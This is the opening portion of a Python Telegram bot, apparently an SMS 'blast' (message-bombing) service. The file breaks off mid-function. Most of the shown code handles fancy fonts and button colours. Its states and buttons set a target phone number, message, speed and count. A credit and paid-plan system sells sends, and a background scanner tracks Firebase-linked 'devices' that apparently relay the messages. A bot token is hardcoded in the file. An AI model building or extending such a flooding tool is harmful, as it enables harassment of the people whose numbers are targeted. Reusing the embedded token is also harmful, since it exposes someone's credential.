import asyncio, json, os, time, logging, random, string, threading, html, re, collections
import inspect
from datetime import datetime
from copy import deepcopy
from collections import defaultdict

import aiohttp
from aiogram import Bot, Dispatcher, F, Router
from aiogram.types import (
    Message, CallbackQuery,
    InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardMarkup, KeyboardButton,
    ChatMemberUpdated,
    FSInputFile,
    BufferedInputFile
)
from aiogram.filters import Command, CommandStart
from aiogram.types import BotCommand, BotCommandScopeAllPrivateChats
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.exceptions import TelegramBadRequest, TelegramRetryAfter

# ================================================================
# 🎨 BUTTON COLOUR SYSTEM — Telegram ke 3 native colours
#    green  -> "success"
#    red    -> "danger"
#    blue   -> "primary"
#    (yellow/orange/purple NAHI hain — unko blue/red par map kiya gaya hai)
# ================================================================
BUTTON_STYLES = {
    "green": "success", "success": "success",
    "red": "danger",    "danger": "danger",
    "blue": "primary",  "primary": "primary",
    "yellow": "primary", "purple": "primary", "orange": "danger",
}

try:
    _IB = inspect.signature(InlineKeyboardButton).parameters
except (TypeError, ValueError):
    _IB = {}
_IB_STYLE = "style" in _IB
_IB_KW    = "api_kwargs" in _IB


def cbtn(text, callback_data=None, *, url=None, color=None):
    """Colour-safe InlineKeyboardButton. Purane library par crash nahi karta."""
    kw = {}
    if url is not None:
        kw["url"] = url
    else:
        kw["callback_data"] = callback_data
    st = BUTTON_STYLES.get(str(color or "").lower())
    if st:
        if _IB_STYLE:
            kw["style"] = st
        elif _IB_KW:
            kw["api_kwargs"] = {"style": st}
    try:
        return InlineKeyboardButton(text=text, **kw)
    except TypeError:
        kw.pop("style", None)
        kw.pop("api_kwargs", None)
        return InlineKeyboardButton(text=text, **kw)


try:
    _KB = inspect.signature(KeyboardButton).parameters
except (TypeError, ValueError):
    _KB = {}
_KB_STYLE = "style" in _KB
_KB_KW    = "api_kwargs" in _KB


def kbtn(text, color=None):
    """Colour-safe KeyboardButton. Purane library par crash nahi karta."""
    st = BUTTON_STYLES.get(str(color or "").lower())
    if not st:
        return KeyboardButton(text)
    btn = None
    try:
        if _KB_STYLE:
            btn = KeyboardButton(text, style=st)
        elif _KB_KW:
            btn = KeyboardButton(text, api_kwargs={"style": st})
    except TypeError:
        btn = None
    if btn is None:
        btn = KeyboardButton(text)
    # request-styler ke bina bhi colour bana rahe (extra safety)
    if not _KB_STYLE:
        try:
            btn.style = st
        except Exception:
            pass
    return btn

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s — %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("BlastBot")

EMOJI_FIRE = "5289722755871162900"      # 🔥
EMOJI_STAR = "5372849966689566579"      # ⭐
EMOJI_ROCKET = "5359664288241829619"    # 🚀
EMOJI_CROWN = "6237927637906364256"     # 👑
EMOJI_SHIELD = "6235476345451716705"    # 🛡
EMOJI_MONEY = "6244678063775289843"     # 💰
EMOJI_PHONE = "6239930832128056797"     # 📱
EMOJI_CHECK = "4958689671950369798"     # ✅
EMOJI_CROSS = "4958900559139570572"     # ❌
EMOJI_WARNING = "4958526153955476488"   # ⚠️
EMOJI_LOCK = "4956719506027185156"      # 🔒
EMOJI_GIFT = "5084613633418199991"      # 🎁
EMOJI_BELL = "5098265504796115765"      # 🔔
EMOJI_GEAR = "5116414868357907335"      # ⚙️
EMOJI_VIDEO = "5372849966689566579"     # 📹

FIRE_EFFECT_ID = "5104841245755180586"

SMALL_CAPS_MAP = str.maketrans(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
    "ᴀʙᴄᴅᴇғɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢᴀʙᴄᴅᴇғɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢ0123456789"
)

def sc(text: str) -> str:
    return text.translate(SMALL_CAPS_MAP)

def esc(text) -> str:
    return html.escape(str(text or ""))

# ================================================================
# 🎨 PREMIUM STYLE — 『👑 𝐃𝐀𝐑𝐊𝐗𝐋𝐎𝐑𝐃 𝐍𝐄𝐓𝐖𝐎𝐑𝐊』
#    First letter of each word = math-bold serif cap (𝐌)
#    Rest of word              = small caps (ᴇ ᴇ ɴ ᴀ ...)
# ================================================================
_UPPER = {
    'A':'𝐀','B':'𝐁','C':'𝐂','D':'𝐃','E':'𝐄','F':'𝐅','G':'𝐆','H':'𝐇',
    'I':'𝐈','J':'𝐉','K':'𝐊','L':'𝐋','M':'𝐌','N':'𝐍','O':'𝐎','P':'𝐏',
    'Q':'𝐐','R':'𝐑','S':'𝐒','T':'𝐓','U':'𝐔','V':'𝐕','W':'𝐖','X':'𝐗',
    'Y':'𝐘','Z':'𝐙',
}
_SMALL = {
    'a':'ᴀ','b':'ʙ','c':'ᴄ','d':'ᴅ','e':'ᴇ','f':'ꜰ','g':'ɢ','h':'ʜ','i':'ɪ',
    'j':'ᴊ','k':'ᴋ','l':'ʟ','m':'ᴍ','n':'ɴ','o':'ᴏ','p':'ᴘ','q':'ǫ','r':'ʀ',
    's':'ꜱ','t':'ᴛ','u':'ᴜ','v':'ᴠ','w':'ᴡ','x':'x','y':'ʏ','z':'ᴢ',
    '0':'𝟎','1':'𝟏','2':'𝟐','3':'𝟑','4':'𝟒','5':'𝟓','6':'𝟔','7':'𝟕','8':'𝟖','9':'𝟗',
}

def premium(text) -> str:
    """'Meena Network' -> '𝐌ᴇᴇɴᴀ 𝐍ᴇᴛᴡᴏʀᴋ' (first letter bold cap, rest small caps)."""
    out, new_word = [], True
    for ch in str(text or ""):
        if ch.isalnum():
            if new_word:
                out.append(_UPPER.get(ch.upper(), ch))
                new_word = False
            else:
                out.append(_SMALL.get(ch.lower(), ch))
        else:
            out.append(ch)
            new_word = True
    return "".join(out)

def styled(name: str, emoji: str = "🛜") -> str:
    """Wrap in the 亗 ... 亗 frame — used for panel/section titles."""
    return f"亗 {premium(name)} {emoji} 亗"

def banner(brand: str = "『👑 𝐃𝐀𝐑𝐊𝐗𝐋𝐎𝐑𝐃 𝐍𝐄𝐓𝐖𝐎𝐑𝐊』") -> str:
    return premium_header(brand)

# ================================================================
# 🎨 4 PREMIUM FONT STYLES — different style per section, as requested.
# ================================================================
def font_bold_smallcaps(text):
    bold_map = {'A': '𝐀', 'B': '𝐁', 'C': '𝐂', 'D': '𝐃', 'E': '𝐄', 'F': '𝐅', 'G': '𝐆', 'H': '𝐇', 'I': '𝐈', 'J': '𝐉', 'K': '𝐊', 'L': '𝐋', 'M': '𝐌', 'N': '𝐍', 'O': '𝐎', 'P': '𝐏', 'Q': '𝐐', 'R': '𝐑', 'S': '𝐒', 'T': '𝐓', 'U': '𝐔', 'V': '𝐕', 'W': '𝐖', 'X': '𝐗', 'Y': '𝐘', 'Z': '𝐙'}
    small_map = {'a': 'ᴀ', 'b': 'ʙ', 'c': 'ᴄ', 'd': 'ᴅ', 'e': 'ᴇ', 'f': 'ꜰ', 'g': 'ɢ', 'h': 'ʜ', 'i': 'ɪ', 'j': 'ᴊ', 'k': 'ᴋ', 'l': 'ʟ', 'm': 'ᴍ', 'n': 'ɴ', 'o': 'ᴏ', 'p': 'ᴘ', 'q': 'ǫ', 'r': 'ʀ', 's': 'ꜱ', 't': 'ᴛ', 'u': 'ᴜ', 'v': 'ᴠ', 'w': 'ᴡ', 'x': 'x', 'y': 'ʏ', 'z': 'ᴢ'}
    return " ".join([bold_map.get(w[0].upper(), w[0]) + "".join([small_map.get(c, c) for c in w[1:].lower()]) if w else "" for w in text.split(" ")])

def font_sans_bold(text):
    upper = {'A': '𝗔', 'B': '𝗕', 'C': '𝗖', 'D': '𝗗', 'E': '𝗘', 'F': '𝗙', 'G': '𝗚', 'H': '𝗛', 'I': '𝗜', 'J': '𝗝', 'K': '𝗞', 'L': '𝗟', 'M': '𝗠', 'N': '𝗡', 'O': '𝗢', 'P': '𝗣', 'Q': '𝗤', 'R': '𝗥', 'S': '𝗦', 'T': '𝗧', 'U': '𝗨', 'V': '𝗩', 'W': '𝗪', 'X': '𝗫', 'Y': '𝗬', 'Z': '𝗭'}
    lower = {'a': '𝗮', 'b': '𝗯', 'c': '𝗰', 'd': '𝗱', 'e': '𝗲', 'f': '𝗳', 'g': '𝗴', 'h': '𝗵', 'i': '𝗶', 'j': '𝗷', 'k': '𝗸', 'l': '𝗹', 'm': '𝗺', 'n': '𝗻', 'o': '𝗼', 'p': '𝗽', 'q': '𝗾', 'r': '𝗿', 's': '𝘀', 't': '𝘁', 'u': '𝘂', 'v': '𝘃', 'w': '𝘄', 'x': '𝘅', 'y': '𝘆', 'z': '𝘇'}
    return "".join([upper.get(c.upper(), c) if c.isupper() else lower.get(c.lower(), c) for c in text])

def font_monospace(text):
    upper = {'A': '𝙰', 'B': '𝙱', 'C': '𝙲', 'D': '𝙳', 'E': '𝙴', 'F': '𝙵', 'G': '𝙶', 'H': '𝙷', 'I': '𝙸', 'J': '𝙹', 'K': '𝙺', 'L': '𝙻', 'M': '𝙼', 'N': '𝙽', 'O': '𝙾', 'P': '𝙿', 'Q': '𝚀', 'R': '𝚁', 'S': '𝚂', 'T': '𝚃', 'U': '𝚄', 'V': '𝚅', 'W': '𝚆', 'X': '𝚇', 'Y': '𝚈', 'Z': '𝚉'}
    lower = {'a': '𝚊', 'b': '𝚋', 'c': '𝚌', 'd': '𝚍', 'e': '𝚎', 'f': '𝚏', 'g': '𝚐', 'h': '𝚑', 'i': '𝚒', 'j': '𝚓', 'k': '𝚔', 'l': '𝚕', 'm': '𝚖', 'n': '𝚗', 'o': '𝚘', 'p': '𝚙', 'q': '𝚚', 'r': '𝚛', 's': '𝚜', 't': '𝚝', 'u': '𝚞', 'v': '𝚟', 'w': '𝚠', 'x': '𝚡', 'y': '𝚢', 'z': '𝚣'}
    return "".join([upper.get(c.upper(), c) if c.isupper() else lower.get(c.lower(), c) for c in text])

def font_fullwidth(text):
    return "".join([chr(ord(c) + 0xFEE0) if '!' <= c <= '~' else c for c in text])

def premium_header(brand: str = "『👑 𝐃𝐀𝐑𝐊𝐗𝐋𝐎𝐑𝐃 𝐍𝐄𝐓𝐖𝐎𝐑𝐊』", emoji: str = "⚡") -> str:
    return f"𓆩⚡ {font_sans_bold(brand)} {emoji}𓆪"

def premium_footer(tagline: str = "Smart, Fast & Easy To Use!") -> str:
    return f"⚡ {font_sans_bold(tagline)}"

def dev_credit_line() -> str:
    """Developer credit + channel, appended under key screens as requested.
    NOTE (FIXED): the decorative name contains a literal "</" with no
    matching ">" — Telegram's HTML parser read that as a broken closing tag
    and rejected the WHOLE message ("can't parse entities: Unexpected end
    tag"). html.escape() neutralizes any <, >, & in the text so it always
    renders safely no matter what symbols are in the stylized name."""
    raw_name = "『👑 𝐃𝐀𝐑𝐊𝐗𝐋𝐎𝐑𝐃 𝐍𝐄𝐓𝐖𝐎𝐑𝐊』"
    return (
        "\n━━━━━━━━━━━━━━━━━━\n"
        f"Devloper:- {esc(raw_name)}\n"
        "Channel:- @HOSTING87076"
    )

def em(emoji_id: str, fallback: str = "⭐") -> str:
    # NOTE (FIXED): <tg-emoji emoji-id="..."> only renders if that exact id is
    # a REAL custom-emoji sticker the bot/account actually has access to.
    # These ids were placeholder numbers, not real ones — Telegram was
    # rejecting the whole message as a bad entity, which earlier looked like
    # (and got misreported as) "message too long". Also, every tag added
    # ~50+ characters of pure overhead per emoji across a message with dozens
    # of emoji, which was a real contributor to length too. Just using the
    # plain unicode fallback is reliable and much shorter.
    return fallback

# ================================================================
# ✒️ PREMIUM SMALL-CAPS BOLD FONT (har message + har button)
#    Har word ka pehla letter CAPS, baaki small-caps.
#    "Welcome" -> "Wᴇʟᴄᴏᴍᴇ"   "Credits" -> "Cʀᴇᴅɪᴛꜱ"
# ================================================================
_UP_MAP = {c: c for c in "ABCDEFGHIJKLMNOPQRSTUVWXYZ"}
_LOW_MAP = {
    'a': 'ᴀ', 'b': 'ʙ', 'c': 'ᴄ', 'd': 'ᴅ', 'e': 'ᴇ', 'f': 'ꜰ', 'g': 'ɢ',
    'h': 'ʜ', 'i': 'ɪ', 'j': 'ᴊ', 'k': 'ᴋ', 'l': 'ʟ', 'm': 'ᴍ', 'n': 'ɴ',
    'o': 'ᴏ', 'p': 'ᴘ', 'q': 'ǫ', 'r': 'ʀ', 's': 'ꜱ', 't': 'ᴛ', 'u': 'ᴜ',
    'v': 'ᴠ', 'w': 'ᴡ', 'x': 'x', 'y': 'ʏ', 'z': 'ᴢ',
    '0': '0', '1': '1', '2': '2', '3': '3', '4': '4', '5': '5', '6': '6',
    '7': '7', '8': '8', '9': '9',
}
# small-cap glyph -> ASCII uppercase (pehla letter CAPS banane ke liye)
_REV_MAP = {v: k.upper() for k, v in _LOW_MAP.items() if k.isalpha()}

# URLs / @mentions / /commands ko bilkul as-is chhodo
_SKIP_RE = re.compile(
    r"https?://\S+"
    r"|t\.me/\S+"
    r"|www\.\S+"
    r"|(?<![\w/])/[A-Za-z_][A-Za-z_0-9_]{0,31}(?![\w/])"
    r"|(?<![\w.@])@[A-Za-z_][A-Za-z_0-9_]{2,31}(?![\w@])"
)
_TAG_RE = re.compile(r"<[^>]{1,200}>")
_RAW_RE = re.compile(r"<(code|pre)\b[^>]*>.*?</\1\s*>", re.I | re.S)


def _cap(ch: str) -> str:
    """Word ka pehla letter -> CAPS (plain ya already-small-cap, dono)."""
    if ch in _REV_MAP:
        return _REV_MAP[ch]
    return _UP_MAP.get(ch.upper(), ch.upper())


def small_caps(text) -> str:
    """Plain (non-HTML) text ko small-caps bold banao. Idempotent."""
    if text is None:
        return text
    out, new_word = [], True
    for ch in str(text):
        if ch.isalnum():
            if new_word:
                out.append(_cap(ch))
                new_word = False
            else:
                out.append(_LOW_MAP.get(ch.lower(), ch))
        else:
            out.append(ch)
            new_word = True
    return "".join(out)


def _caps_plain(chunk: str) -> str:
    """_SKIP_RE wale spans (URL/mention/command) as-is, baaki small-caps."""
    out, pos = [], 0
    for m in _SKIP_RE.finditer(chunk):
        out.append(small_caps(chunk[pos:m.start()]))
        out.append(m.group(0))
        pos = m.end()
    out.append(small_caps(chunk[pos:]))
    return "".join(out)


def _caps_html(txt: str) -> str:
    """HTML tags chhod ke andar ka text small-caps."""
    out, pos, tags = [], 0, _TAG_RE.findall(txt)
    for i, chunk in enumerate(_TAG_RE.split(txt)):
        out.append(_caps_plain(chunk))
        if i < len(tags):
            out.append(tags[i])
    return "".join(out)


def style_text(text) -> str:
    """HTML-safe small-caps. <code>/<pre> andar ka text bilkul untouched."""
    if text is None:
        return text
    try:
        txt = str(text)
        if "<" not in txt:
            return _caps_plain(txt)
        # <code>/<pre> blocks pehle alag karo -> unme kabhi haath nahi lagta
        out, pos = [], 0
        for m in _RAW_RE.finditer(txt):
            out.append(_caps_html(txt[pos:m.start()]))
            out.append(m.group(0))
            pos = m.end()
        out.append(_caps_html(txt[pos:]))
        return "".join(out)
    except Exception as e:
        log.error(f"style_text failed: {e}")
        return text


# ================================================================
# 🎨 COLOUR RESOLVER — semantic + balanced (blue dominant nahi)
# ================================================================
_POS_WORDS = set(
    "add create generate enable unban join verify check confirm save buy "
    "purchase redeem send export download refresh next promote start submit "
    "approve forward pay claim allow resume grant award apply open yes on".split()
)
_NEG_WORDS = set(
    "back cancel stop clear delete remove ban disable exit close demote "
    "reject reset no revoke mute block decline del bug off".split()
)
_INFO_WORDS = set(
    "stats help info dashboard profile about menu settings history list log "
    "view report ping detail status control plan track protect protected "
    "welcome broadcast activity videos video fb firebase users user owners "
    "owner admins admin credits credit panel home edit preview text media "
    "chat toggle rule guide smart clipboard file random".split()
)
_ORDER = ("success", "danger", "primary")
# small-cap glyph -> plain ASCII lowercase (already-styled labels ko dobara samajhne ke liye)
_GLYPH_ASCII = {v: k for k, v in _LOW_MAP.items()}


def _decap(text) -> str:
    return "".join(_GLYPH_ASCII.get(ch, ch) for ch in str(text or ""))


def _tokens(*args) -> list:
    buf = _decap(" ".join(str(a or "") for a in args)).lower()
    return [t for t in re.split(r"[^a-z0-9]+", buf) if t]


def resolve_color(label=None, callback_data=None) -> str:
    """Label/callback se semantic colour nikalo (blue default)."""
    toks = _tokens(callback_data, label)
    for w in toks:
        if w in _POS_WORDS:
            return "success"
    for w in toks:
        if w in _NEG_WORDS:
            return "danger"
    for w in toks:
        if w in _INFO_WORDS:
            return "primary"
    return "primary"


def balance_rows(rows) -> list:
    """Ek keyboard ki rows -> per-button colour list.

    rows = [[{"label":..., "data":..., "color":...}, ...], ...]
    Rules: row ke andar same colour repeat nahi, aur blue dominant nahi
    (blue <= green + red). Explicit "color" ko preference milti hai.
    """
    styles = []
    for row in rows:
        styles.append([
            BUTTON_STYLES.get(str(b.get("color") or "").lower())
            or resolve_color(b.get("label"), b.get("data"))
            for b in row
        ])
    counts = {"success": 0, "danger": 0, "primary": 0}
    for i, row in enumerate(rows):
        used = set()
        for j in range(len(row)):
            s = styles[i][j]
            if s in used:
                for cand in sorted(_ORDER, key=lambda c: counts[c]):
                    if cand not in used:
                        s = cand
                        break
            used.add(s)
            counts[s] += 1
            styles[i][j] = s
    guard = 0
    while counts["primary"] > counts["success"] + counts["danger"] and guard < 400:
        guard += 1
        done = False
        for i in range(len(rows) - 1, -1, -1):
            for j in range(len(rows[i]) - 1, -1, -1):
                if styles[i][j] != "primary":
                    continue
                alt = "success" if counts["success"] <= counts["danger"] else "danger"
                others = [styles[i][k] for k in range(len(rows[i])) if k != j]
                if alt not in others:
                    styles[i][j] = alt
                    counts["primary"] -= 1
                    counts[alt] += 1
                    done = True
                    break
            if done:
                break
        if done:
            continue
        for i in range(len(rows)):
            for j in range(len(rows[i])):
                if styles[i][j] == "primary":
                    alt = "success" if counts["success"] <= counts["danger"] else "danger"
                    styles[i][j] = alt
                    counts["primary"] -= 1
                    counts[alt] += 1
                    done = True
                    break
            if done:
                break
        if not done:
            break
    return styles

# ================================================================
# 🎨 CENTRAL APPLY — har outgoing message/edit/alert yahin se guzarta hai
#    Sirf DIKHNE WALA text + button colour badalta hai.
#    Handler / callback_data / force-join / photo logic bilkul untouched.
# ================================================================
_MSG_TEXT_KEYS = ("text", "caption")
_ALLOWED_STYLES = ("success", "danger", "primary")


def _apply_markup(markup):
    """Inline/reply keyboard ke har button ko colour do + text small-caps karo."""
    try:
        if markup is None:
            return markup
        rows = getattr(markup, "inline_keyboard", None)
        if rows is None:
            kb_rows = getattr(markup, "keyboard", None)
            if kb_rows is not None:
                for row in kb_rows:
                    for b in row:
                        try:
                            b.text = style_text(b.text)
                        except Exception:
                            pass
            return markup
        for row in rows:
            local = [getattr(b, "style", None) for b in row]
            for j, b in enumerate(row):
                cb = getattr(b, "callback_data", None)
                if getattr(b, "style", None) not in _ALLOWED_STYLES:
                    if cb is None:
                        lo = "primary"                       # url / info buttons
                    else:
                        lo = resolve_color(b.text, cb)
                else:
                    lo = getattr(b, "style")
                others = [c for k, c in enumerate(local) if k != j and c]
                if lo in others:
                    for cand in _ORDER:
                        if cand not in others:
                            lo = cand
                            break
                try:
                    b.style = lo
                except Exception:
                    lo = others[0] if others else "primary"
                local[j] = lo
            # ek hi row mein same colour do baar nahi
            seen = []
            for b in row:
                st = getattr(b, "style", None)
                if st in seen:
                    for cand in _ORDER:
                        if cand not in seen:
                            try:
                                b.style = cand
                            except Exception:
                                pass
                            break
                seen.append(getattr(b, "style", None))
        return markup
    except Exception as e:
        log.error(f"style markup failed: {e}")
        return markup


def _apply_outgoing(method, bot=None):
    """Ek TelegramMethod par small-caps + colour apply karo (in-place)."""
    try:
        name = type(method).__name__
        if name == "AnswerCallbackQuery":
            txt = getattr(method, "text", None)
            if txt:
                setattr(method, "text", style_text(txt))
            return method

        mode = getattr(method, "parse_mode", None)
        if isinstance(mode, str):
            mode_up = mode.upper()
        else:
            mode_up = None
        apply_txt = mode_up == "HTML"   # sirf HTML mode par hi style karo

        if apply_txt:
            for key in _MSG_TEXT_KEYS:
                if not hasattr(method, key):
                    continue
                val = getattr(method, key, None)
                if val:
                    setattr(method, key, style_text(val))
        elif mode_up is None:
            if bot is not None:
                try:
                    dp = getattr(bot.default, "parse_mode", None)
                    if isinstance(dp, str) and dp.upper() == "HTML":
                        apply_txt = True
                        for key in _MSG_TEXT_KEYS:
                            if hasattr(method, key):
                                val = getattr(method, key, None)
                                if val:
                                    setattr(method, key, style_text(val))
                except Exception:
                    pass

        markup = getattr(method, "reply_markup", None)
        if markup is not None:
            setattr(method, "reply_markup", rebalance_markup(_apply_markup(markup)))
        return method
    except Exception as e:
        log.error(f"style outgoing failed: {e}")
        return method


def rebalance_markup(markup):
    """Keyboard bane hue colours ko globally rebalance karo (blue dominant nahi)."""
    try:
        rows = getattr(markup, "inline_keyboard", None)
        if not rows:
            return markup
        plan = balance_rows([
            [{"label": getattr(b, "text", ""), "data": getattr(b, "callback_data", None),
              "color": getattr(b, "style", None)} for b in row]
            for row in rows
        ])
        for i, row in enumerate(rows):
            for j, b in enumerate(row):
                try:
                    b.style = plan[i][j]
                except Exception:
                    pass
        return markup
    except Exception as e:
        log.error(f"rebalance failed: {e}")
        return markup


def install_style_engine(bot):
    """Request pipeline par styler chadhao — ek hi choke point, sab kuch cover.

    aiogram ka public request-middleware use hota hai (koi private method
    patch nahi), isliye yeh future aiogram versions par bhi safe rehta hai.
    """
    try:
        session = getattr(bot, "session", None)
        manager = getattr(session, "middleware", None)
        if manager is None:
            log.error("Style engine: bot.session.middleware nahi mila, styling OFF")
            return False

        if getattr(manager, "_meena_engine", False):
            return True

        async def _meena_styler(make_request, bot_, method):
            _apply_outgoing(method, bot_)
            return await make_request(bot_, method)

        manager.register(_meena_styler)
        manager._meena_engine = True
        log.info("🎨 Style engine installed (small-caps + button colours)")
        return True
    except Exception as e:
        log.error(f"Style engine install FAILED: {e}")
        return False

def btn(text: str, callback_data: str, emoji_id: str = None, fallback_emoji: str = "", color: str = None) -> InlineKeyboardButton:
    # NOTE (FIXED): icon_custom_emoji_id is NOT a real InlineKeyboardButton field
    # in the Bot API — it was silently doing nothing, AND the old code dropped
    # fallback_emoji whenever emoji_id was set, which is exactly why buttons
    # showed no emoji at all. Buttons can only carry a plain unicode emoji
    # character in their text, so we always bake it in now.
    # Rule: ALL inline buttons use font_bold_smallcaps + semantic colour.
    prefix = fallback_emoji or "•"
    label = f"{prefix} {font_bold_smallcaps(text)}".strip()
    return cbtn(label, callback_data, color=color or resolve_color(text, callback_data))

def btn_url(text: str, url: str, emoji_id: str = None, fallback_emoji: str = "", color: str = "primary") -> InlineKeyboardButton:
    prefix = fallback_emoji or "•"
    label = f"{prefix} {font_bold_smallcaps(text)}".strip()
    return cbtn(label, url=url, color=color)

def style_btn(text: str, style: str = "primary", request_contact: bool = False, request_location: bool = False) -> KeyboardButton:
    kb_btn = kbtn(sc(text), color=style)
    return kb_btn

def default_reply_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [kbtn("🚀 Sᴛᴀʀᴛ Bʟᴀꜱᴛ", color="green"), kbtn("📹 Vɪᴅᴇᴏꜱ", color="blue")],
            [kbtn("💰 Cʀᴇᴅɪᴛꜱ", color="blue"), kbtn("🛑 Sᴛᴏᴘ Bʟᴀꜱᴛ", color="red")]
        ],
        resize_keyboard=True
    )

MAIN_OWNER = 7097654045
SUPER_ADMIN_NAME = "@HOSTING87076"
SUPER_ADMIN_LINK = "https://t.me/STARKNETWORKCHANNEL"
SUPER_ADMINS = [7097654045]

# OWNER_ID: env se lo, warna MAIN_OWNER. 0 => owner-only commands skip.
try:
    OWNER_ID = int(os.getenv("OWNER_ID", str(MAIN_OWNER)) or 0)
except (TypeError, ValueError):
    OWNER_ID = MAIN_OWNER

BOT_TOKEN = "9293977654:AAH_AyV8WgkFxthE8YAHwhP5VVuBs6vG6qg"
LOG_CHANNEL_ID = -1005765540721

_DATA_FILE = "blast_data.json"
_VERSION = "v3.2-PREMIUM"
_PROGRESS_UPDATE_INTERVAL = 1.0
_SEND_DELAY = 0.3
_BACKGROUND_SCAN_INTERVAL = 60.0

SPEED_FAST = 0.05
SPEED_MEDIUM = 0.2
SPEED_SLOW = 0.5
SPEED_DEFAULT = SPEED_MEDIUM

# ---- BULK ADD (TXT / CLIPBOARD) SPEED SETTINGS --------------------------
# URLs ko itni "lanes" mein baant kar chalaya jaata hai (background parallel).
_ADD_LANE_COUNT = 5          # 532 URLs -> 5 lanes
_ADD_MAX_PARALLEL = 50       # total parallel requests (sab lanes milakar)
_ADD_REQ_TIMEOUT = 9.0       # ek single HTTP request ka timeout (bulk path)
_ADD_URL_TIMEOUT = 60.0      # ek poore URL ka hard cap — isse zyada kabhi nahi rukega

async def send_fire_effect_private(bot: Bot, chat_id: int):
    try:
        async with aiohttp.ClientSession() as session:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
            payload = {"chat_id": chat_id, "text": "🔥", "message_effect_id": FIRE_EFFECT_ID}
            async with session.post(url, json=payload, timeout=5) as resp:
                res = await resp.json()
                if res.get("ok"):
                    msg_id = res["result"]["message_id"]
                    await asyncio.sleep(2)
                    del_url = f"https://api.telegram.org/bot{BOT_TOKEN}/deleteMessage"
                    await session.post(del_url, json={"chat_id": chat_id, "message_id": msg_id})
    except Exception as e:
        log.warning(f"Fire Effect Trigger Failed: {e}")

async def send_channel_log(bot: Bot, text: str):
    try:
        await bot.send_message(LOG_CHANNEL_ID, text, parse_mode="HTML")
    except Exception as e:
        log.error(f"Failed to send channel log: {e}")

class UserSession:
    __slots__ = ['uid', 'cancelled', 'sent', 'failed', 'task', 'start_time', 'lock', 'number', 'target_uid']

    def __init__(self, uid: int):
        self.uid = uid
        self.cancelled = False
        self.sent = 0
        self.failed = 0
        self.task = None
        self.start_time = time.time()
        self.lock = asyncio.Lock()
        self.number = None
        self.target_uid = None

USER_SESSIONS = {}
SESSIONS_LOCK = asyncio.Lock()
CACHED_DEVICES = []
CACHED_FULL_REPORT = ""  # regenerated every scan cycle (~1 min) - see background_firebase_scanner
LIVE_PANEL_MESSAGES = {}  # uid -> message_id of their open owner/admin panel, auto-edited every scan cycle
ACTIVE_LIVE_PANELS = {}  # uid -> (chat_id, message_id) of their currently-open owner/admin panel,
                          # auto-edited with fresh stats every scan cycle (~1 min) - no manual refresh needed
LAST_SCAN_TIME = 0
SCANNING_IN_PROGRESS = False
SCAN_STATUS = f"{em(EMOJI_WARNING, '⏳')} ɴᴏᴛ sᴛᴀʀᴛᴇᴅ"
DEVICE_HEALTH_LOG = []
FB_DEVICE_COUNTS = {}
SCAN_LOCK = asyncio.Lock()
PROTECTED_NUMBERS = {}

# NOTE (SPEED FIX): jab bulk add (TXT / clipboard / 200-ok) chal raha hota hai,
# tab background scanner ko thodi der rukna chahiye — warna dono mil kar
# network kha jaate hain aur bulk add bahut slow lagega. 0 hone par scanner
# normal speed se chalta hai.
BULK_ADD_ACTIVE = 0
BULK_ADD_IDLE_FLAG = asyncio.Event()
BULK_ADD_IDLE_FLAG.set()

class S(StatesGroup):
    send_number = State()
    send_message = State()
    send_speed = State()
    send_count = State()
    owner_send_number = State()
    owner_send_message = State()
    owner_send_speed = State()
    owner_send_count = State()
    admin_send_number = State()
    admin_send_message = State()
    admin_send_speed = State()
    admin_send_count = State()
    redeem_code = State()
    add_firebase = State()
    add_firebase_file = State()
    add_fb_200 = State()          # 🟢 ADD FIREBASE 200 OK — clipboard/text paste
    add_fb_200_file = State()     # 🟢 ADD FIREBASE 200 OK — .txt file upload
    add_owner = State()
    add_admin = State()
    ban_user = State()
    unban_user = State()
    broadcast = State()
    fj_add_channel = State()
    fj_add_link = State()
    add_plan_name = State()
    add_plan_price = State()
    add_plan_credits = State()
    add_plan_link = State()
    add_credits_uid = State()
    add_credits_amount = State()
    deduct_credits_uid = State()
    deduct_credits_amount = State()
    gen_redeem_credits = State()
    gen_redeem_uses = State()
    gen_redeem_validity = State()
    set_ref_credits = State()
    protect_number = State()
    track_number = State()
    transfer_credits_uid = State()
    transfer_credits_amount = State()
    add_all_credits_amount = State()
    deduct_all_credits_amount = State()
    user_credit_add = State()
    user_credit_remove = State()
    user_chat_msg = State()
    add_video = State()
    report_bug = State()
    welcome_text = State()
    welcome_media = State()
    fj_text = State()
    fj_media = State()

def _default_data() -> dict:
    return {
        "owners": [MAIN_OWNER],
        "admins": [],
        "banned": [],
        "free_mode": False,
        "approved": [],
        "firebases": [],
        "users": {},
        "stats": {"total_sent": 0, "total_failed": 0, "api_usage": {}},
        "premium": {"ref_credits": 3},
        "force_join": {"enabled": False, "channels": [], "text": None, "media": None, "media_type": None},
        "welcome": {"enabled": True, "text": None, "media": None, "media_type": None},
        "pricing": {"plans": []},
        "redeem_codes": {},
        "settings": {"ref_credits": 3, "max_owners": 6},
        "sms_history": {},
        "activity_log": [],
        "protected_numbers": {},
        "videos": []
    }

def load() -> dict:
    if os.path.exists(_DATA_FILE):
        try:
            with open(_DATA_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            default = _default_data()
            for k, v in default.items():
                if k not in data:
                    data[k] = v
            if MAIN_OWNER not in data.get("owners", []):
                data["owners"].insert(0, MAIN_OWNER)
            for uid_str, u in data.get("users", {}).items():
                if "credits" not in u:
                    u["credits"] = 0
                if "sms_history" not in u:
                    u["sms_history"] = []
            return data
        except Exception as e:
            log.error(f"Load error: {e}")
    d = _default_data()
    save(d)
    return d

def save(d: dict):
    with open(_DATA_FILE, "w", encoding="utf-8") as f:
        json.dump(d, f, indent=2, ensure_ascii=False)

def reg_user(uid: int, name: str, d: dict) -> bool:
    k = str(uid)
    if k not in d["users"]:
